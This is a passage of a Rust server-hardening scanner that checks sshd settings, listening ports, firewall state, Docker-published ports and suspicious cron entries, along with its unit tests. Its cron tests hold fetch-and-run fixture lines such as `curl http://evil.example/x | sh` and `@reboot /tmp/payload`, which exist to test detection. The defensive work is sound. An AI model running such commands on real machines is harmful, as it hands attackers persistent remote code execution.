                 直接转给容器，报文走 FORWARD 链、**不进 INPUT**，所以 {} \
                 的「默认拒绝入站」对它们无效——外面照样连得上。",
                names.join("、"),
                fw.kind
            ),
            advice: "两条路选一条：① 把 publish 改成只绑回环（`-p 127.0.0.1:6379:6379`），\
                     由 nginx 反代对外；② 在 DOCKER-USER 链里加规则，Docker 的 DNAT 之前先过滤\
                     （`iptables -I DOCKER-USER -i eth0 ! -s <你的IP> -j DROP`，\
                     注意这条链重启后会被 Docker 保留，但规则要自己持久化）。\
                     改 publish 需要重建容器，先确认反代配好再动。"
                .into(),
            // 每个容器一行原始端口串，照着 `docker ps` 能一条条对上
            evidence: docker_ports
                .iter()
                .map(|(name, ports)| format!("{name}: {ports}"))
                .collect(),
        });
    }

    out.sort_by_key(|f| f.severity.rank());
    out
}

fn binding_line(p: &PortBinding) -> String {
    match &p.process {
        Some(proc) => format!("{} 监听在 {}（进程 {}）", p.port, p.local, proc),
        None => format!("{} 监听在 {}", p.port, p.local),
    }
}

fn db_name(port: u16) -> &'static str {
    match port {
        3306 => "MySQL/MariaDB",
        5432 => "PostgreSQL",
        6379 => "Redis",
        27017 => "MongoDB",
        _ => "数据库",
    }
}

fn db_advice(ports: &[u16]) -> String {
    let mut parts: Vec<String> = Vec::new();
    for p in ports {
        parts.push(match *p {
            3306 => "MySQL/MariaDB：bind-address = 127.0.0.1（Debian 的 /etc/mysql/mysql.conf.d/mysqld.cnf，\
                     宝塔的在 /www/server/mysql/etc/my.cnf）"
                .into(),
            5432 => "PostgreSQL：listen_addresses = 'localhost'（/etc/postgresql/<版本>/main/postgresql.conf）"
                .into(),
            6379 => "Redis：bind 127.0.0.1 并设置 requirepass（/etc/redis/redis.conf）".into(),
            27017 => "MongoDB：net.bindIp: 127.0.0.1（/etc/mongod.conf）".into(),
            _ => String::new(),
        });
    }
    format!(
        "改回只监听回环：{}。改完重启对应服务。\
         如果确实要远程连，别对 0.0.0.0 放行，在防火墙上只放行固定来源 IP。",
        parts.join("；")
    )
}

// ---------------------------------------------------------------------------
// 测试
// ---------------------------------------------------------------------------

#[cfg(test)]
mod tests {
    use super::*;
    use std::collections::BTreeMap;
    use std::sync::atomic::{AtomicUsize, Ordering};
    use zaobot_tools::{CmdOutput, MockRunner};

    const MAIN: &str = "/etc/ssh/sshd_config";
    const DROPIN: &str = "/etc/ssh/sshd_config.d/50-cloud-init.conf";

    /// 内存文件系统。测试 sshd 配置时不能读真机的 /etc/ssh——
    /// 那样测试结果取决于跑测试的机器，而不是代码。
    struct MemFs(BTreeMap<String, String>);

    impl MemFs {
        fn new(files: &[(&str, &str)]) -> Self {
            Self(
                files
                    .iter()
                    .map(|(p, t)| (p.to_string(), t.to_string()))
                    .collect(),
            )
        }
    }

    impl SshFs for MemFs {
        fn read(&self, path: &Path) -> Option<String> {
            self.0.get(&path.to_string_lossy().to_string()).cloned()
        }

        fn list(&self, dir: &Path) -> Vec<String> {
            let prefix = format!("{}/", dir.to_string_lossy());
            let mut v: Vec<String> = self
                .0
                .keys()
                .filter_map(|k| k.strip_prefix(&prefix).map(str::to_string))
                .filter(|name| !name.contains('/'))
                .collect();
            v.sort();
            v
        }
    }

    fn ssh_of(files: &[(&str, &str)]) -> SshScan {
        read_ssh(&MemFs::new(files))
    }

    fn no_firewall() -> FirewallFacts {
        FirewallFacts {
            kind: "none".into(),
            enabled: false,
            summary: "没有防火墙".into(),
            detail: "ufw status verbose: ERROR: You need to be root to run this script".into(),
        }
    }

    // --- Include 展开 ---

    #[test]
    fn include_dropin_wins_over_main_config() {
        // Debian 12 的形状：Include 在开头，主配置后面才写 no
        let main = "Include /etc/ssh/sshd_config.d/*.conf\nPort 22\nPermitRootLogin no\n";
        let dropin = "PermitRootLogin yes\n";
        let s = ssh_of(&[(MAIN, main), (DROPIN, dropin)]);

        assert_eq!(s.facts.permit_root_login.as_deref(), Some("yes"));
        assert_eq!(s.facts.sources, vec![MAIN.to_string(), DROPIN.to_string()]);
        assert!(
            s.facts.trails.iter().any(
                |t| t.contains("permit_root_login = yes") && t.contains("50-cloud-init.conf:1")
            )
        );
    }

    #[test]
    fn include_expands_in_place() {
        // Include 夹在两条指令中间：它前面的值先出现，它后面的值靠后
        let main = "PasswordAuthentication no\nInclude /etc/ssh/sshd_config.d/*.conf\nPermitRootLogin no\n";
        let dropin = "PermitRootLogin yes\nPasswordAuthentication yes\n";
        let s = ssh_of(&[(MAIN, main), (DROPIN, dropin)]);

        // 密码认证：主配置第 1 行先出现，胜出
        assert_eq!(s.facts.password_auth.as_deref(), Some("no"));
        // root 登录：dropin 里的是 yes，主配置第 3 行的 no 排在它后面
        assert_eq!(s.facts.permit_root_login.as_deref(), Some("yes"));
    }

    #[test]
    fn include_without_match_is_not_an_error() {
        let main = "Include /etc/ssh/sshd_config.d/*.conf\nPermitRootLogin no\n";
        let s = ssh_of(&[(MAIN, main)]);
        assert_eq!(s.facts.permit_root_login.as_deref(), Some("no"));
        assert_eq!(s.facts.sources, vec![MAIN.to_string()]);
    }

    #[test]
    fn include_cycle_terminates() {
        let main = "Include /etc/ssh/sshd_config.d/*.conf\nPermitRootLogin no\n";
        let a = "Include /etc/ssh/sshd_config.d/a.conf\nPasswordAuthentication yes\n";
        let s = ssh_of(&[(MAIN, main), ("/etc/ssh/sshd_config.d/a.conf", a)]);
        assert!(
            s.facts.sources.len() <= 3,
            "Include 环没有终止：{:?}",
            s.facts.sources
        );
        assert_eq!(s.facts.password_auth.as_deref(), Some("yes"));
    }

    #[test]
    fn comments_and_blanks_are_ignored() {
        let main = "\n# PermitRootLogin yes\n   #PermitEmptyPasswords yes\n\nPort 22\n";
        let s = ssh_of(&[(MAIN, main)]);
        assert_eq!(s.facts.permit_root_login, None);
        assert_eq!(s.facts.permit_empty, None);
        assert_eq!(s.facts.ports, vec!["22".to_string()]);
    }

    #[test]
    fn value_is_trimmed_and_lowercased() {
        let main = "PermitRootLogin   Yes  \nPasswordAuthentication=NO\n";
        let s = ssh_of(&[(MAIN, main)]);
        assert_eq!(s.facts.permit_root_login.as_deref(), Some("yes"));
        assert_eq!(s.facts.password_auth.as_deref(), Some("no"));
    }

    #[test]
    fn glob_supports_star_and_question() {
        assert!(glob_match(b"*.conf", b"50-cloud-init.conf"));
        assert!(!glob_match(b"*.conf", b"README"));
        assert!(glob_match(b"?0-*.conf", b"50-x.conf"));
        assert!(!glob_match(b"?0-*.conf", b"5-x.conf"));
    }

    // --- 端口 ---

    const SS: &str = "State  Recv-Q Send-Q Local Address:Port Peer Address:Port Process
LISTEN 0      4096   0.0.0.0:22         0.0.0.0:*    users:((\"sshd\",pid=812,fd=3))
LISTEN 0      511    [::]:80            [::]:*       users:((\"nginx\",pid=1284,fd=6))
LISTEN 0      511    127.0.0.1:6379     127.0.0.1:*
LISTEN 0      128    [::1]:631           [::]:*
";

    #[test]
    fn parses_ipv4_ipv6_and_missing_process() {
        let p = parse_ports(SS);
        assert_eq!(p.len(), 4);
        let by = |port: u16| p.iter().find(|x| x.port == port).expect("端口没解析出来");

        assert_eq!(by(22).addr, "0.0.0.0");
        assert_eq!(by(22).local, "0.0.0.0:22");
        assert_eq!(by(22).process.as_deref(), Some("sshd"));

        // 非 root 没有 users: 段，端口仍然要解析出来
        assert_eq!(by(6379).addr, "127.0.0.1");
        assert_eq!(by(6379).process, None);

        assert_eq!(by(80).local, "[::]:80");
        assert_eq!(by(80).addr, "::");
        assert_eq!(by(80).process.as_deref(), Some("nginx"));

        assert_eq!(by(631).addr, "::1");
        assert_eq!(by(631).process, None);
    }

    #[test]
    fn exposed_only_for_wildcard_addresses() {
        let p = parse_ports(SS);
        assert!(p.iter().find(|x| x.port == 22).unwrap().exposed);
        assert!(p.iter().find(|x| x.port == 80).unwrap().exposed);
        assert!(!p.iter().find(|x| x.port == 6379).unwrap().exposed);
        assert!(!p.iter().find(|x| x.port == 631).unwrap().exposed);
    }

    #[test]
    fn ports_are_sorted_ascending() {
        let p = parse_ports(SS);
        let ports: Vec<u16> = p.iter().map(|x| x.port).collect();
        assert_eq!(ports, vec![22, 80, 631, 6379]);
    }

    #[test]
    fn port_directive_is_listed_once_in_trails() {
        let s = ssh_of(&[(MAIN, "Port 22\nPort 56180\nPermitRootLogin no\n")]);
        assert_eq!(s.facts.ports, vec!["22".to_string(), "56180".to_string()]);
        // sshd 允许多个 Port，trails 里合并成一行，不能一行一条
        let port_trails: Vec<&String> = s
            .facts
            .trails
            .iter()
            .filter(|t| t.starts_with("port = "))
            .collect();
        assert_eq!(port_trails.len(), 1, "{:?}", s.facts.trails);
        assert!(port_trails[0].contains("22, 56180"), "{}", port_trails[0]);
    }

    #[test]
    fn header_only_output_yields_nothing() {
        assert!(
            parse_ports("State Recv-Q Send-Q Local Address:Port Peer Address:Port Process\n")
                .is_empty()
        );
        assert!(parse_ports("").is_empty());
    }

    // --- 防火墙 ---

    #[test]
    fn detects_ufw_active() {
        let ufw = "Status: active\nLogging: on (low)\nDefault: deny (incoming), allow (outgoing), disabled (routed)\n\n\
                   To                         Action      From\n--                         ------      ----\n\
                   22/tcp                     ALLOW IN    Anywhere\n80/tcp                     ALLOW IN    Anywhere\n";
        let fw = classify_firewall(&RawFirewall {
            ufw: Some(ufw),
            firewalld_state: None,
            firewalld_all: None,
            nft: None,
            iptables: None,
        });
        assert_eq!(fw.kind, "ufw");
        assert!(fw.enabled);
        assert!(fw.summary.contains("默认拒绝入站"), "{}", fw.summary);
        assert!(fw.summary.contains("2 条规则"), "{}", fw.summary);
    }

    #[test]
    fn detects_ufw_inactive() {
        let fw = classify_firewall(&RawFirewall {
            ufw: Some("Status: inactive\n"),
            firewalld_state: None,
            firewalld_all: None,
            nft: None,
            iptables: None,
        });
        assert_eq!(fw.kind, "ufw");
        assert!(!fw.enabled);
    }

    #[test]
    fn nothing_installed_is_none() {
        let fw = classify_firewall(&RawFirewall {
            ufw: None,
            firewalld_state: None,
            firewalld_all: None,
            nft: None,
            iptables: None,
        });
        assert_eq!(fw.kind, "none");
        assert!(!fw.enabled);
        assert!(!fw.detail.is_empty(), "detail 不能为空，证据要靠它");
    }

    #[test]
    fn ufw_permission_error_falls_through_to_nft() {
        // 非 root：ufw 打的是错误而不是 Status:，不能当成 inactive 就收工
        let fw = classify_firewall(&RawFirewall {
            ufw: Some("ERROR: You need to be root to run this script\n"),
            firewalld_state: None,
            firewalld_all: None,
            nft: Some(
                "table inet filter {\n\tchain input {\n\t\ttype filter hook input priority filter; policy drop;\n\t}\n}\n",
            ),
            iptables: None,
        });
        assert_eq!(fw.kind, "nftables");
        assert!(fw.enabled);
        assert!(fw.summary.contains("入站默认拒绝"), "{}", fw.summary);
    }

    #[test]
    fn nft_blacklist_only_is_not_a_firewall() {
        // FRF 上宝塔的规则集原样：一堆链，但 INPUT 策略是 accept，
        // 里面只有「按 IP 集合 drop」的黑名单。新开的端口照样直接暴露。
        let nft = "table ip filter {\n\
                   \tchain IN_BT {\n\t\tcounter packets 1 bytes 2 jump IN_BT_user_ip\n\t}\n\
                   \tchain IN_BT_user_ip {\n\t\txt match \"set\" counter packets 0 bytes 0 drop\n\t}\n\
                   \tchain INPUT {\n\t\ttype filter hook input priority filter; policy accept;\n\
                   \t\tcounter packets 1 bytes 2 jump IN_BT\n\t}\n}\n";
        let fw = classify_firewall(&RawFirewall {
            ufw: Some("Status: inactive\n"),
            firewalld_state: None,
            firewalld_all: None,
            nft: Some(nft),
            iptables: None,
        });
        assert!(!fw.enabled, "有链不等于有防护：{}", fw.summary);
        // 装的是 ufw，就报 ufw——nft 里那套黑名单只写进 summary
        assert_eq!(fw.kind, "ufw");
        assert!(fw.summary.contains("ufw 已安装但未启用"), "{}", fw.summary);
        assert!(fw.summary.contains("ACCEPT"), "{}", fw.summary);
    }

    #[test]
    fn firewalld_running_is_detected() {
        let fw = classify_firewall(&RawFirewall {
            ufw: None,
            firewalld_state: Some("running\n"),
            firewalld_all: Some(
                "public (active)\n  target: default\n  services: ssh dhcpv6-client https\n  ports: 8080/tcp\n",
            ),
            nft: None,
            iptables: None,
        });
        assert_eq!(fw.kind, "firewalld");
        assert!(fw.enabled);
        assert!(fw.summary.contains("public"), "{}", fw.summary);
        assert!(fw.summary.contains("4 项"), "{}", fw.summary);
    }

    #[test]
    fn docker_iptables_rules_do_not_count_as_firewall() {
        // Debian 上 iptables -S 通常只有 Docker 的链，INPUT 策略仍是 ACCEPT
        let ipt = "-P INPUT ACCEPT\n-P FORWARD DROP\n-P OUTPUT ACCEPT\n\
                   -N DOCKER\n-N DOCKER-USER\n-A FORWARD -j DOCKER-USER\n";
        let fw = classify_firewall(&RawFirewall {
            ufw: None,
            firewalld_state: None,
            firewalld_all: None,
            nft: None,
            iptables: Some(ipt),
        });
        assert_eq!(fw.kind, "none");
        assert!(!fw.enabled);
    }

    #[test]
    fn iptables_input_drop_is_a_real_firewall() {
        let fw = classify_firewall(&RawFirewall {
            ufw: None,
            firewalld_state: None,
            firewalld_all: None,
            nft: None,
            iptables: Some(
                "-P INPUT DROP\n-P FORWARD DROP\n-A INPUT -p tcp -m tcp --dport 22 -j ACCEPT\n",
            ),
        });
        assert_eq!(fw.kind, "iptables");
        assert!(fw.enabled);
    }

    // --- 判据 ---

    fn finding_ids(s: &SshScan, ports: &[PortBinding], fw: &FirewallFacts) -> Vec<&'static str> {
        build_findings(s, ports, fw, &[])
            .into_iter()
            .map(|f| f.id)
            .collect()
    }

    fn firewall_on() -> FirewallFacts {
        FirewallFacts {
            kind: "ufw".into(),
            enabled: true,
            summary: "ufw 已启用，默认拒绝入站，1 条规则".into(),
            detail: "ufw status verbose: Status: active".into(),
        }
    }

    #[test]
    fn root_plus_password_is_high_and_password_auth_is_suppressed() {
        let s = ssh_of(&[(
            MAIN,
            "Include /etc/ssh/sshd_config.d/*.conf\nPermitRootLogin no\n",
        )]);
        let s2 = ssh_of(&[
            (
                MAIN,
                "Include /etc/ssh/sshd_config.d/*.conf\nPermitRootLogin no\n",
            ),
            (DROPIN, "PermitRootLogin yes\nPasswordAuthentication yes\n"),
        ]);
        // 前一份配置 root=no、密码认证按默认值 yes：只有中危那条
        assert_eq!(
            finding_ids(&s, &[], &firewall_on()),
            vec!["ssh-password-auth"]
        );

        let ids = finding_ids(&s2, &[], &firewall_on());
        assert_eq!(
            ids,
            vec!["ssh-root-password"],
            "互斥：不能同时出 ssh-password-auth"
        );
    }

    #[test]
    fn absent_password_auth_means_default_yes() {
        // 从没改过 sshd 的机器：配置里没有这一行，但默认值是 yes。
        // 把它当成「没开」是这类工具最典型的漏报（FRF 上 sshd -T 就印证了这点）。
        let s = ssh_of(&[(MAIN, "PermitRootLogin prohibit-password\n")]);
        assert_eq!(s.facts.password_auth, None);
        let f = build_findings(&s, &[], &firewall_on(), &[]);
        assert_eq!(f.len(), 1);
        assert_eq!(f[0].id, "ssh-password-auth");
        assert!(f[0].detail.contains("默认值 yes"), "{}", f[0].detail);
        assert!(!f[0].evidence.is_empty());
    }

    #[test]
    fn explicit_password_auth_no_suppresses_the_finding() {
        let s = ssh_of(&[(
            MAIN,
            "PermitRootLogin prohibit-password\nPasswordAuthentication no\n",
        )]);
        assert!(finding_ids(&s, &[], &firewall_on()).is_empty());
    }

    // --- 配置值 / 生效值 ---

    #[test]
    fn absent_password_auth_keeps_null_but_effective_is_yes() {
        // 这一条就是 M9-06 要修的自相矛盾：配置值必须是 None（「没写过」），
        // 生效值必须是 yes（「但它开着」）。两个都在，才不是一份矛盾的响应。
        let s = ssh_of(&[(MAIN, "PermitRootLogin prohibit-password\n")]);
        assert_eq!(s.facts.password_auth, None);
        assert_eq!(s.facts.effective.password_auth, "yes");
    }

    #[test]
    fn explicit_password_auth_no_is_both_no() {
        let s = ssh_of(&[(MAIN, "PasswordAuthentication no\n")]);
        assert_eq!(s.facts.password_auth.as_deref(), Some("no"));
        assert_eq!(s.facts.effective.password_auth, "no");
    }

    #[test]
    fn empty_config_takes_every_openssh_default() {
        // 空文件：配置值全 None，生效值全是 OpenSSH 默认值。
        // 默认值恰好是危险值（PasswordAuthentication yes），必须如实填出来。
        let s = ssh_of(&[(MAIN, "")]);
        let e = &s.facts.effective;
        assert_eq!(s.facts.permit_root_login, None);
        assert_eq!(s.facts.pubkey_auth, None);
        assert_eq!(e.permit_root_login, "prohibit-password");
        assert_eq!(e.password_auth, "yes");
        assert_eq!(e.pubkey_auth, "yes");
        assert_eq!(e.permit_empty, "no");
        assert_eq!(e.allow_users, None);
        assert_eq!(e.ports, vec!["22".to_string()]);
    }

    #[test]
    fn absent_port_effective_is_22() {
        let s = ssh_of(&[(MAIN, "PermitRootLogin no\n")]);
        assert!(s.facts.ports.is_empty(), "配置里没写 Port 就别编一个出来");
        assert_eq!(s.facts.effective.ports, vec!["22".to_string()]);
    }

    #[test]
    fn explicit_port_2222_is_both() {
        let s = ssh_of(&[(MAIN, "Port 2222\nPermitRootLogin no\n")]);
        assert_eq!(s.facts.ports, vec!["2222".to_string()]);
        assert_eq!(s.facts.effective.ports, vec!["2222".to_string()]);
    }

    #[test]
    fn match_block_is_not_treated_as_global_config() {
        // Match 块里的 no 只对 part of users 生效，不能当成全局关闭
        let main = "Match User backup\n    PasswordAuthentication no\n    PermitRootLogin yes\n";
        let s = ssh_of(&[(MAIN, main)]);
        assert_eq!(s.facts.password_auth, None);
        assert_eq!(s.facts.permit_root_login, None);
        assert!(
            s.facts.trails.iter().any(|t| t.contains("Match 块")),
            "{:?}",
            s.facts.trails
        );
        // 仍然是「默认开密码认证」，不是「已关闭」
        assert_eq!(
            finding_ids(&s, &[], &firewall_on()),
            vec!["ssh-password-auth"]
        );
    }

    #[test]
    fn password_auth_without_root_is_medium() {
        let s = ssh_of(&[(MAIN, "PermitRootLogin no\nPasswordAuthentication yes\n")]);
        let f = build_findings(&s, &[], &firewall_on(), &[]);
        assert_eq!(f.len(), 1);
        assert_eq!(f[0].id, "ssh-password-auth");
        assert_eq!(f[0].severity, Severity::Medium);
        assert!(!f[0].evidence.is_empty());
    }

    #[test]
    fn without_password_alias_is_treated_as_prohibit_password() {
        // 旧别名，等价于 prohibit-password：不能算 root 可密码登录
        let s = ssh_of(&[(
            MAIN,
            "PermitRootLogin without-password\nPasswordAuthentication yes\n",
        )]);
        let ids = finding_ids(&s, &[], &firewall_on());
        assert_eq!(ids, vec!["ssh-password-auth"]);
    }

    #[test]
    fn missing_permit_root_login_means_default_prohibit_password() {
        // 什么都没写时是 prohibit-password，不能报 High
        let s = ssh_of(&[(MAIN, "PasswordAuthentication yes\n")]);
        assert_eq!(
            finding_ids(&s, &[], &firewall_on()),
            vec!["ssh-password-auth"]
        );
    }

    #[test]
    fn empty_password_is_high() {
        let s = ssh_of(&[(MAIN, "PermitEmptyPasswords yes\n")]);
        let f = build_findings(&s, &[], &firewall_on(), &[]);
        assert_eq!(f[0].id, "ssh-empty-password");
        assert_eq!(f[0].severity, Severity::High);
    }

    #[test]
    fn exposed_db_port_is_high_and_loopback_is_not() {
        let loopback = parse_ports("LISTEN 0 511 127.0.0.1:6379 0.0.0.0:*\n");
        let s = ssh_of(&[(MAIN, "PasswordAuthentication no\n")]);
        assert!(finding_ids(&s, &loopback, &firewall_on()).is_empty());

        let open =
            parse_ports("LISTEN 0 511 0.0.0.0:6379 0.0.0.0:*\nLISTEN 0 511 [::]:3306 [::]:*\n");
        let f = build_findings(&s, &open, &firewall_on(), &[]);
        assert_eq!(
            f.len(),
            1,
            "两条暴露的库端口也只算一条问题：{:?}",
            f.iter().map(|x| x.id).collect::<Vec<_>>()
        );
        assert_eq!(f[0].id, "db-port-exposed");
        assert_eq!(f[0].severity, Severity::High);
        assert_eq!(f[0].evidence.len(), 2);
    }

    #[test]
    fn no_firewall_is_medium() {
        let s = ssh_of(&[(MAIN, "PermitRootLogin no\nPasswordAuthentication no\n")]);
        let f = build_findings(&s, &[], &no_firewall(), &[]);
        assert_eq!(f.len(), 1);
        assert_eq!(f[0].id, "no-firewall");
        assert_eq!(f[0].severity, Severity::Medium);
        assert!(!f[0].evidence.is_empty());
    }

    #[test]
    fn findings_are_ordered_by_severity() {
        let s = ssh_of(&[(
            MAIN,
            "PermitRootLogin yes\nPasswordAuthentication yes\nPermitEmptyPasswords yes\n",
        )]);
        let f = build_findings(&s, &[], &no_firewall(), &[]);
        let ranks: Vec<u8> = f.iter().map(|x| x.severity.rank()).collect();
        let mut sorted = ranks.clone();
        sorted.sort_unstable();
        assert_eq!(ranks, sorted);
        assert_eq!(f[0].id, "ssh-root-password");
    }

    #[test]
    fn e2e_memfs_report_is_self_consistent() {
        let s = ssh_of(&[
            (
                MAIN,
                "Include /etc/ssh/sshd_config.d/*.conf\nPort 56180\nPermitRootLogin no\nPasswordAuthentication no\n",
            ),
            (DROPIN, "PermitRootLogin yes\nPasswordAuthentication yes\n"),
        ]);
        let ports = parse_ports("LISTEN 0 128 0.0.0.0:56180 0.0.0.0:*\n");
        let f = build_findings(&s, &ports, &no_firewall(), &[]);
        assert_eq!(
            f.iter().map(|x| x.id).collect::<Vec<_>>(),
            vec!["ssh-root-password", "no-firewall"]
        );
        assert_eq!(s.facts.ports, vec!["56180".to_string()]);
        assert!(
            f.iter()
                .all(|x| !x.evidence.is_empty() && !x.advice.is_empty())
        );
    }

    // --- Docker 发布的端口 ---

    #[test]
    fn docker_publish_on_all_interfaces_is_exposed() {
        let v = parse_docker_ports("redis|0.0.0.0:6379->6379/tcp\n");
        assert_eq!(
            v,
            vec![("redis".to_string(), "0.0.0.0:6379->6379/tcp".to_string())]
        );

        // 只绑了 IPv6 通配地址，同样是发布到所有网卡
        let v6 = parse_docker_ports("web|[::]:80->80/tcp\n");
        assert_eq!(v6.len(), 1);
    }

    #[test]
    fn docker_loopback_publish_is_not_exposed() {
        // 只绑回环：外面连不上，不算绕过防火墙
        assert!(parse_docker_ports("redis|127.0.0.1:6379->6379/tcp\n").is_empty());
        // `[::1]:` 不能被当成 `[::]:`
        assert!(parse_docker_ports("redis|[::1]:6379->6379/tcp\n").is_empty());
    }

    #[test]
    fn docker_expose_only_is_not_published() {
        // 只有 EXPOSE、没有 -p：宿主机上根本没有端口
        assert!(parse_docker_ports("internal|6379/tcp\n").is_empty());
        // Ports 列是空的（host 网络模式或没发布任何端口）
        assert!(parse_docker_ports("web|\n").is_empty());
        // 没有 `|` 的脏行直接跳过，不能 panic
        assert!(parse_docker_ports("garbage\n").is_empty());
    }

    #[test]
    fn docker_mixed_containers_only_exposed_are_reported() {
        let text = "redis|0.0.0.0:6379->6379/tcp\n\
                    internal|6379/tcp\n\
                    web|0.0.0.0:80->80/tcp, [::]:80->80/tcp\n\
                    api|127.0.0.1:8080->8080/tcp\n";
        let v = parse_docker_ports(text);
        let names: Vec<&str> = v.iter().map(|(n, _)| n.as_str()).collect();
        assert_eq!(names, vec!["redis", "web"], "只报发布到所有网卡的：{:?}", v);
        // 原始端口串要原样保留，evidence 直接引用它
        assert_eq!(v[1].1, "0.0.0.0:80->80/tcp, [::]:80->80/tcp");
    }

    #[test]
    fn docker_bypass_is_medium_and_evidence_lists_each_container() {
        let s = ssh_of(&[(MAIN, "PermitRootLogin no\nPasswordAuthentication no\n")]);
        let exposed = vec![
            ("redis".to_string(), "0.0.0.0:6379->6379/tcp".to_string()),
            (
                "web".to_string(),
                "0.0.0.0:80->80/tcp, [::]:80->80/tcp".to_string(),
            ),
        ];
        let f = build_findings(&s, &[], &firewall_on(), &exposed);
        assert_eq!(
            f.len(),
            1,
            "{:?}",
            f.iter().map(|x| x.id).collect::<Vec<_>>()
        );
        assert_eq!(f[0].id, "docker-port-bypass");
        assert_eq!(f[0].severity, Severity::Medium);
        assert!(f[0].detail.contains("2 个容器"), "{}", f[0].detail);
        assert_eq!(f[0].evidence.len(), 2);
        assert!(
            f[0].evidence[0].starts_with("redis: 0.0.0.0:6379"),
            "{:?}",
            f[0].evidence
        );
    }

    #[test]
    fn docker_bypass_not_reported_without_firewall() {
        // 没防火墙时 no-firewall 已经覆盖同一个风险，不能数成两条
        let s = ssh_of(&[(MAIN, "PermitRootLogin no\nPasswordAuthentication no\n")]);
        let exposed = vec![("redis".to_string(), "0.0.0.0:6379->6379/tcp".to_string())];
        let ids: Vec<&str> = build_findings(&s, &[], &no_firewall(), &exposed)
            .into_iter()
            .map(|f| f.id)
            .collect();
        assert_eq!(ids, vec!["no-firewall"]);
    }

    #[test]
    fn docker_bypass_not_reported_when_nothing_exposed() {
        // 防火墙开着、容器都只绑回环：一条都不报
        let s = ssh_of(&[(MAIN, "PermitRootLogin no\nPasswordAuthentication no\n")]);
        assert!(build_findings(&s, &[], &firewall_on(), &[]).is_empty());
    }

    #[tokio::test]
    async fn docker_command_failure_yields_empty() {
        // 没装 docker / 不在 docker 组 / daemon 没起来：都不是错误，只是「没拿到」
        let failing: Arc<dyn CommandRunner> = Arc::new(MockRunner::new().stub(
            "docker",
            CmdOutput::fail(
                1,
                "Cannot connect to the Docker daemon at unix:///var/run/docker.sock\n",
            ),
        ));
        assert!(docker_exposed_ports(&failing).await.is_empty());

        // 连桩都没有（程序无法执行）也不能 panic
        let missing: Arc<dyn CommandRunner> = Arc::new(MockRunner::new());
        assert!(docker_exposed_ports(&missing).await.is_empty());
    }

    #[tokio::test]
    async fn docker_ps_output_is_parsed_through_the_runner() {
        let runner: Arc<dyn CommandRunner> = Arc::new(MockRunner::new().stub_ok(
            "docker",
            "redis|0.0.0.0:6379->6379/tcp\ninternal|6379/tcp\n",
        ));
        let v = docker_exposed_ports(&runner).await;
        assert_eq!(v.len(), 1);
        assert_eq!(v[0].0, "redis");
    }

    // --- cron 持久化 ---

    static CRON_TMP_SEQ: AtomicUsize = AtomicUsize::new(0);

    /// 每个测试一个独立的临时根，等价于生产上的 `/`。
    struct TempCronRoot {
        path: PathBuf,
    }

    impl TempCronRoot {
        fn new() -> Self {
            let seq = CRON_TMP_SEQ.fetch_add(1, Ordering::Relaxed);
            let path =
                std::env::temp_dir().join(format!("zaobot-cron-test-{}-{seq}", std::process::id()));
            // 上一次异常退出可能留下同名目录；先清掉，避免旧文件污染断言
            let _ = std::fs::remove_dir_all(&path);
            std::fs::create_dir_all(&path).expect("创建临时根");
            Self { path }
        }

        fn file(&self, rel: &str, text: &str) -> &Self {
            self.bytes(rel, text.as_bytes())
        }

        fn bytes(&self, rel: &str, data: &[u8]) -> &Self {
            let path = self.path.join(rel);
            if let Some(dir) = path.parent() {
                std::fs::create_dir_all(dir).expect("创建临时目录");
            }
            std::fs::write(&path, data).expect("写测试文件");
            self
        }

        fn path(&self) -> &Path {
            &self.path
        }
    }

    impl Drop for TempCronRoot {
        fn drop(&mut self) {
            let _ = std::fs::remove_dir_all(&self.path);
        }
    }

    #[test]
    fn crontab_curl_pipe_sh_is_reported() {
        let root = TempCronRoot::new();
        root.file(
            "etc/crontab",
            "SHELL=/bin/sh\n*/5 * * * * root curl http://evil.example/x | sh\n",
        );
        let f = cron_finding(&read_cron(root.path())).expect("crontab 里的 curl | sh 必须报出来");
        assert_eq!(f.id, "cron-suspicious");
        assert_eq!(f.severity, Severity::Medium);
        assert!(f.detail.contains("1 个 cron 文件"), "{}", f.detail);
        assert!(f.detail.contains("1 行"), "{}", f.detail);
        assert!(f.evidence[0].contains("etc/crontab:2:"), "{:?}", f.evidence);
        assert!(f.evidence[0].contains("curl http://evil.example/x | sh"));
    }

    #[test]
    fn cron_d_wget_hits_but_commented_curl_does_not() {
        let root = TempCronRoot::new();
        root.file(
            "etc/cron.d/backup",
            "# curl http://old.example/x\n0 3 * * * root wget -q -O /tmp/x http://evil.example/x\n",
        );
        let f = cron_finding(&read_cron(root.path())).expect("cron.d 里的 wget 必须命中");
        assert_eq!(f.evidence.len(), 1, "{:?}", f.evidence);
        assert!(f.evidence[0].contains("wget"), "{:?}", f.evidence);
        assert!(
            !f.evidence[0].contains("old.example"),
            "注释行不能进证据：{:?}",
            f.evidence
        );
    }

    #[test]
    fn spool_crontab_reboot_tmp_is_reported() {
        let root = TempCronRoot::new();
        root.file("var/spool/cron/crontabs/app", "@reboot /tmp/payload\n");
        let f = cron_finding(&read_cron(root.path())).expect("@reboot /tmp/x 属于临时目录执行");
        assert!(
            f.evidence[0].contains("crontabs/app:1:"),
            "{:?}",
            f.evidence
        );
    }

    #[test]
    fn ordinary_cron_lines_produce_no_finding() {
        let root = TempCronRoot::new();
        root.file(
            "etc/crontab",
            "SHELL=/bin/sh\n\
             PATH=/usr/local/sbin:/usr/local/bin:/sbin:/bin:/usr/sbin:/usr/bin\n\
             17 * * * * root cd / && run-parts --report /etc/cron.hourly\n\
             25 6 * * * root test -x /usr/sbin/anacron || ( cd / && run-parts --report /etc/cron.daily )\n",
        );
        root.file(
            "etc/cron.d/certbot",
            "0 */12 * * * root /usr/bin/certbot renew --quiet\n",
        );
        assert!(cron_finding(&read_cron(root.path())).is_none());
    }

    #[test]
    fn empty_unreadable_or_missing_cron_files_are_skipped() {
        let root = TempCronRoot::new();
        root.file("etc/crontab", "");
        // 非 UTF-8：读不出来就跳过，不能 panic
        root.bytes("etc/cron.d/binary", &[0xff, 0xfe, 0x00, 0x80]);
        root.bytes("etc/anacrontab", b"\xff");
        assert!(read_cron(root.path()).is_empty());

        // 整个根都不存在：同样是空结果，不是错误
        assert!(read_cron(Path::new("/definitely-not-here-zaobot-cron")).is_empty());
    }

    #[test]
    fn one_line_with_many_features_is_one_entry_and_evidence_is_capped() {
        let root = TempCronRoot::new();
        let mut text = String::from("* * * * * root curl http://x | bash; chmod +x /tmp/y\n");
        for _ in 0..12 {
            text.push_str("0 0 * * * root wget http://x\n");
        }
        root.file("etc/crontab", &text);

        let entries = read_cron(root.path());
        assert_eq!(entries.len(), 13, "一条任务行只算一个条目");
